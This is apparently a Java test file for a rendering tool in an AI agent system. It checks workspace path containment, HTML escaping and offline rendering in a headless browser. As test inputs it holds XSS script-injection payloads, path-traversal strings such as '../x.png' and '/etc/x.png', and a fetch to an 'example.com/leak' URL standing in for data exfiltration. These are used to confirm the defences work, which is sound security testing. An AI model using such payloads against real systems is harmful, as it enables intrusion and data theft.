///usr/bin/env jbang "$0" "$@" ; exit $?
//JAVA 26+
//SOURCES ../projects/t-kiwi/tools/tool-render/RenderTool.java
//SOURCES ../projects/t-kiwi/tools/tool-render/Chromium.java

import com.fasterxml.jackson.databind.JsonNode;
import java.nio.file.*;
import java.util.*;

/**
 * RenderTests — tools/render (tool.render):
 *   1. the request: kind from the extension, paths kept inside the workspace, the input errors;
 *   2. the page: text escaped into it, a broken Vega-Lite spec refused up front;
 *   3. the browser (skipped when no Edge/Chrome is found): every kind draws a PNG, PDF works,
 *      a Mermaid/Vega-Lite error is an error, and the page reaches no network;
 *   4. the whole call on a temporary workspace: a Markdown file with a relative image becomes a
 *      PNG next to it, announced; a source is never overwritten.
 *
 * It re-runs itself with MK8_WORKSPACE_DIR set to a temporary folder: the owner's workspace is
 * never touched.   Run from the repository root:   jbang tests/RenderTests.java
 */
public class RenderTests {

    static final Path ROOT = Path.of(System.getProperty("user.dir")).toAbsolutePath().normalize();
    static int passed = 0, failed = 0, skipped = 0;

    public static void main(String[] args) throws Exception {
        if (System.getenv("MK8_WORKSPACE_DIR") == null) { System.exit(relaunch()); return; }
        RenderTool.LIB = ROOT.resolve("projects/t-kiwi/tools/tool-render/lib");
        RenderTool.SCRATCH = Files.createTempDirectory("render-scratch");
        RenderTool.ISOLATED = Set.of("steward");

        test("request: kind from the extension, output name from the source", RenderTests::kinds);
        test("request: paths stay inside the workspace", RenderTests::paths);
        test("request: input errors are clear", RenderTests::inputErrors);
        test("page: text is escaped, a broken Vega-Lite spec is refused", RenderTests::pages);
        test("isolation: the same agents as the filesystem tool (render and compute)", RenderTests::sameIsolated);

        boolean browser;
        try { Chromium.call(b -> true); browser = true; }
        catch (Exception e) { browser = false; skipped++; System.out.println("  SKIP  browser tests (" + e.getMessage() + ")"); }
        if (browser) {
            test("browser: svg, mermaid, vega-lite, markdown and html draw a PNG", RenderTests::everyKind);
            test("browser: pdf", RenderTests::pdf);
            test("browser: a Mermaid or Vega-Lite mistake is an error", RenderTests::drawErrors);
            test("browser: the page reaches no network", RenderTests::offline);
            test("call: a Markdown file with a relative image → PNG, announced", RenderTests::wholeCall);
            test("call: preview writes without sending to the owner", RenderTests::preview);
            test("call: an isolated agent reads and writes its own scratch, unannounced", RenderTests::isolated);
        }
        Chromium.close();
        PluginDelete.tree(RenderTool.SCRATCH);
        System.out.println("\n" + passed + " passed, " + failed + " failed, " + skipped + " skipped");
        System.exit(failed == 0 ? 0 : 1);
    }

    /** This same program, with a temporary workspace. */
    static int relaunch() throws Exception {
        Path ws = Files.createTempDirectory("render-ws");
        String java = ProcessHandle.current().info().command().orElse("java");
        var pb = new ProcessBuilder(java, "-cp", System.getProperty("java.class.path"), "RenderTests").inheritIO();
        pb.environment().put("MK8_WORKSPACE_DIR", ws.toString());
        try { return pb.start().waitFor(); }
        finally { PluginDelete.tree(ws); }
    }

    // ── 1. The request ────────────────────────────────────────────────────────

    static void kinds() {
        check(RenderTool.kindOf("a/grafico.SVG").equals("svg"), "svg");
        check(RenderTool.kindOf("rel.htm").equals("html"), "htm");
        check(RenderTool.kindOf("artigo.md").equals("markdown"), "md");
        check(RenderTool.kindOf("fluxo.mmd").equals("mermaid"), "mmd");
        check(RenderTool.kindOf("btc.vl.json").equals("vega-lite"), "vl.json");
        check(RenderTool.kindOf("dados.json").isEmpty() && RenderTool.kindOf("x.png").isEmpty(), "unknown extensions");
        check(RenderTool.baseName("btc.vl.json").equals("btc"), RenderTool.baseName("btc.vl.json"));
        check(RenderTool.baseName("pasta/artigo.md").equals(Path.of("pasta/artigo").toString()), RenderTool.baseName("pasta/artigo.md"));
    }

    static void paths() {
        Path ws = Path.of(System.getenv("MK8_WORKSPACE_DIR")).toAbsolutePath().normalize();
        check(RenderTool.inWorkspace("a/b.png").equals(ws.resolve("a/b.png")), "relative");
        check(RenderTool.inWorkspace("workspace/b.png").equals(ws.resolve("b.png")), "workspace/ prefix");
        for (String bad : List.of("../x.png", "a/../../x.png", ROOT.resolve("x.png").toString(), "/etc/x.png", "."))
            expect(SecurityException.class, () -> RenderTool.inWorkspace(bad), bad);
    }

    static void inputErrors() throws Exception {
        String[][] cases = {
            {"{}", "either 'source'"},
            {"{\"source\":\"a.md\",\"content\":\"x\"}", "either 'source'"},
            {"{\"content\":\"x\"}", "'kind' is required"},
            {"{\"content\":\"x\",\"kind\":\"latex\"}", "unknown kind"},
            {"{\"content\":\"x\",\"kind\":\"svg\"}", "'output' is required"},
            {"{\"content\":\"x\",\"kind\":\"svg\",\"output\":\"a.png\",\"format\":\"gif\"}", "format must be"},
            {"{\"source\":\"nao-existe.md\"}", "file not found"},
        };
        for (String[] c : cases) {
            try { RenderTool.job(json(c[0]), null); throw new AssertionError(c[0] + ": accepted"); }
            catch (IllegalArgumentException e) { check(e.getMessage().contains(c[1]), c[0] + " → " + e.getMessage()); }
        }
        var job = RenderTool.job(json("{\"content\":\"x\",\"kind\":\"mermaid\",\"output\":\"d/fluxo\",\"format\":\"pdf\"}"), null);
        check(job.output().getFileName().toString().equals("fluxo.pdf") && job.width() == 1000, "output/width: " + job);
        check(RenderTool.job(json("{\"content\":\"x\",\"kind\":\"markdown\",\"output\":\"a.png\"}"), null).width() == 820, "markdown width");
    }

    // ── 2. The page ───────────────────────────────────────────────────────────

    static void pages() throws Exception {
        String m = RenderTool.page("mermaid", "A --> B</pre><script>alert(1)</script>");
        check(m.contains("A --&gt; B&lt;/pre&gt;&lt;script&gt;") && !m.contains("<script>alert"), "mermaid not escaped");
        String v = RenderTool.page("vega-lite", "{\"title\":\"</script><script>alert(1)</script>\"}");
        check(!v.contains("</script><script>alert"), "vega-lite spec closes the script");
        expect(Exception.class, () -> RenderTool.page("vega-lite", "{mark: bar"), "broken JSON");
        check(RenderTool.page("markdown", "| a |\n|---|\n| 1 |").contains("<table>"), "markdown tables");
    }

    // ── 3. The browser ────────────────────────────────────────────────────────

    static final String SVG = "<svg xmlns='http://www.w3.org/2000/svg' width='200' height='100'><rect width='200' height='100' fill='#f7931a'/></svg>";
    static final String VEGA = "{\"data\":{\"values\":[{\"d\":\"a\",\"v\":3},{\"d\":\"b\",\"v\":5}]},\"mark\":\"bar\","
            + "\"encoding\":{\"x\":{\"field\":\"d\"},\"y\":{\"field\":\"v\",\"type\":\"quantitative\"}}}";

    static void everyKind() throws Exception {
        Map<String, String> samples = new LinkedHashMap<>();
        samples.put("svg", SVG);
        samples.put("mermaid", "sequenceDiagram\n  Dono->>Kiwi: gráfico do bitcoin\n  Kiwi-->>Dono: PNG");
        samples.put("vega-lite", VEGA);
        samples.put("markdown", "# Relatório\n\nTexto com **negrito** e acentuação: ção.\n\n| a | b |\n|---|---|\n| 1 | 2 |");
        samples.put("html", "<!DOCTYPE html><html><body style='display:flex;gap:8px'><div>flex</div><div>ok</div></body></html>");
        for (var s : samples.entrySet()) {
            byte[] png = draw(s.getKey(), s.getValue(), "png");
            int[] wh = pngSize(png);
            check(wh[0] > 20 && wh[1] > 20, s.getKey() + ": " + wh[0] + "x" + wh[1]);
        }
        int[] svg = pngSize(draw("svg", SVG, "png"));                 // the element (200x100 + padding, at 2x), not the page
        check(svg[0] < 600 && svg[1] < 400 && svg[0] >= 400, "svg cropped to its element at 2x: " + svg[0] + "x" + svg[1]);
    }

    static void pdf() throws Exception {
        byte[] pdf = draw("markdown", "# PDF\n\nolá", "pdf");
        check(new String(pdf, 0, 5).equals("%PDF-"), "not a PDF");
    }

    static void drawErrors() {
        try { draw("mermaid", "flowchart LR\n  A -->", "png"); throw new AssertionError("broken mermaid drawn"); }
        catch (Exception e) { check(String.valueOf(e.getMessage()).startsWith("mermaid:"), "mermaid error: " + e.getMessage()); }
        try { draw("vega-lite", "{\"mark\":\"nonsense\"}", "png"); throw new AssertionError("broken vega-lite drawn"); }
        catch (Exception e) { check(String.valueOf(e.getMessage()).startsWith("vega-lite:"), "vega error: " + e.getMessage()); }
    }

    static void offline() throws Exception {
        int before = RenderTool.BLOCKED.get();
        draw("html", "<html><body><img src='https://example.com/x.png'>"
                + "<script>fetch('https://example.com/leak?d=1').catch(()=>{})</script></body></html>", "png");
        check(RenderTool.BLOCKED.get() >= before + 1, "a remote request was not stopped");
        int b2 = RenderTool.BLOCKED.get();
        draw("markdown", "![x](../../fora.png)", "png");                  // outside the workspace: refused, not served
        check(RenderTool.BLOCKED.get() == b2, "the counter is for remote requests only");
    }

    static byte[] draw(String kind, String text, String format) throws Exception {
        Path ws = Path.of(System.getenv("MK8_WORKSPACE_DIR")).toAbsolutePath().normalize();
        return RenderTool.draw(new RenderTool.Job(text, kind, "", ws.resolve("x." + format), "x." + format, format, 800, null));
    }

    // ── 4. The whole call ─────────────────────────────────────────────────────

    static void wholeCall() throws Exception {
        Path ws = Path.of(System.getenv("MK8_WORKSPACE_DIR")).toAbsolutePath().normalize();
        Files.createDirectories(ws.resolve("rel"));
        Files.writeString(ws.resolve("rel/logo.svg"), SVG);
        Files.writeString(ws.resolve("rel/nota.md"), "# Nota\n\n![logo](logo.svg)\n");
        String sent = call("test", null, "{\"source\":\"rel/nota.md\"}");
        check(sent.contains("rendered rel/nota.png"), "result: " + sent);
        check(sent.contains("workspace.file.updated") && sent.contains("nota.png"), "not announced: " + sent);
        check(pngSize(Files.readAllBytes(ws.resolve("rel/nota.png")))[1] > 100, "png too small");
        Files.writeString(ws.resolve("rel/odd.png"), SVG);                // an SVG saved as .png: the output would be itself
        expect(IllegalArgumentException.class, () -> RenderTool.job(json("{\"source\":\"rel/odd.png\",\"kind\":\"svg\"}"), null),
                "output over the source");
    }

    static void preview() throws Exception {
        String sent = call("writer", null,
                "{\"content\":\"flowchart LR\\n  A-->B\",\"kind\":\"mermaid\",\"output\":\"p/rascunho.png\",\"preview\":true}");
        check(sent.contains("rendered p/rascunho.png") && sent.contains("preview: not sent"), "result: " + sent);
        check(!sent.contains("workspace.file.updated"), "a preview was announced: " + sent);
        check(Files.isRegularFile(workspace().resolve("p/rascunho.png")), "preview not written");
    }

    static void isolated() throws Exception {
        Path ws = workspace(), mine = RenderTool.SCRATCH.resolve("steward");
        Files.createDirectories(mine.resolve("obj"));
        Files.createDirectories(ws.resolve("obj"));
        Files.writeString(ws.resolve("obj/meta.md"), "# do dono\n");                          // the owner's version
        Files.writeString(mine.resolve("obj/meta.md"), "# do steward\n\n![l](logo.svg)\n");   // the steward's draft wins
        Files.writeString(ws.resolve("obj/logo.svg"), SVG);                                   // an owner's image it links to
        String sent = call("steward", null, "{\"source\":\"obj/meta.md\"}");
        check(sent.contains("rendered obj/meta.png") && sent.contains("in your scratch"), "result: " + sent);
        check(!sent.contains("workspace.file.updated"), "a scratch file was announced: " + sent);
        check(Files.isRegularFile(mine.resolve("obj/meta.png")), "not in the scratch");
        check(!Files.exists(ws.resolve("obj/meta.png")), "the owner's workspace was written");

        String writer = call("writer", null, "{\"source\":\"obj/meta.md\",\"output\":\"obj/dono.png\"}");
        check(writer.contains("workspace.file.updated") && Files.isRegularFile(ws.resolve("obj/dono.png")), "writer: " + writer);

        call("workflow", "steward", "{\"content\":\"<p>x</p>\",\"kind\":\"html\",\"output\":\"obj/t.png\"}");
        check(Files.isRegularFile(mine.resolve("obj/t.png")) && !Files.exists(ws.resolve("obj/t.png")),
                "a workflow task on behalf of the steward wrote the owner's workspace");
        expect(IllegalArgumentException.class, () -> RenderTool.scratchOf("../x"), "agent id");
    }

    static void sameIsolated() throws Exception {
        Path tools = ROOT.resolve("projects/t-kiwi/tools");
        var render = Workspace.isolatedAgents(KernelEvent.MAPPER.readTree(Files.readString(tools.resolve("tool-render/plugin.json"))));
        var fs = Workspace.isolatedAgents(KernelEvent.MAPPER.readTree(Files.readString(tools.resolve("tool-filesystem/plugin.json"))));
        check(!render.isEmpty() && render.equals(fs), "render isolates " + render + ", filesystem " + fs);
        var compute = Workspace.isolatedAgents(KernelEvent.MAPPER.readTree(Files.readString(tools.resolve("tool-compute/plugin.json"))));
        check(compute.equals(fs), "compute isolates " + compute + ", filesystem " + fs);
    }

    /** One tool.render call from {@code source} (optionally on behalf of an agent); what the tool sent. */
    static String call(String source, String onBehalfOf, String input) throws Exception {
        var payload = KernelEvent.MAPPER.createObjectNode().put("name", "tool.render");
        if (onBehalfOf != null) payload.put("onBehalfOf", onBehalfOf);
        payload.set("input", json(input));
        var out = new java.io.ByteArrayOutputStream();
        RenderTool.handle(KernelEvent.MAPPER.writeValueAsString(KernelEvent.withCorrelation(
                "capability.tool.render", payload.toString(), source, "c-1", "s-1")), out);
        return out.toString(java.nio.charset.StandardCharsets.UTF_8);
    }

    static Path workspace() { return Path.of(System.getenv("MK8_WORKSPACE_DIR")).toAbsolutePath().normalize(); }

    // ── helpers ───────────────────────────────────────────────────────────────

    static int[] pngSize(byte[] b) {
        check(b.length > 24 && (b[0] & 0xff) == 0x89 && b[1] == 'P' && b[2] == 'N' && b[3] == 'G', "not a PNG");
        var bb = java.nio.ByteBuffer.wrap(b, 16, 8);
        return new int[]{bb.getInt(), bb.getInt()};
    }

    static JsonNode json(String s) throws Exception { return KernelEvent.MAPPER.readTree(s); }

    static final class PluginDelete {
        static void tree(Path p) {
            try (var w = Files.walk(p)) {
                w.sorted(Comparator.reverseOrder()).forEach(f -> { try { Files.deleteIfExists(f); } catch (Exception ignored) {} });
            } catch (Exception ignored) {}
        }
    }

    interface Body { void run() throws Exception; }

    static void test(String name, Body b) {
        try { b.run(); passed++; System.out.println("  PASS  " + name); }
        catch (Throwable t) { failed++; System.out.println("  FAIL  " + name + " → " + t.getMessage()); }
    }

    static void expect(Class<? extends Throwable> type, Body b, String what) {
        try { b.run(); }
        catch (Throwable t) { if (type.isInstance(t)) return; throw new AssertionError(what + ": expected " + type.getSimpleName() + ", got " + t); }
        throw new AssertionError(what + ": expected " + type.getSimpleName() + ", nothing thrown");
    }

    static void check(boolean ok, String why) { if (!ok) throw new AssertionError(why); }
}
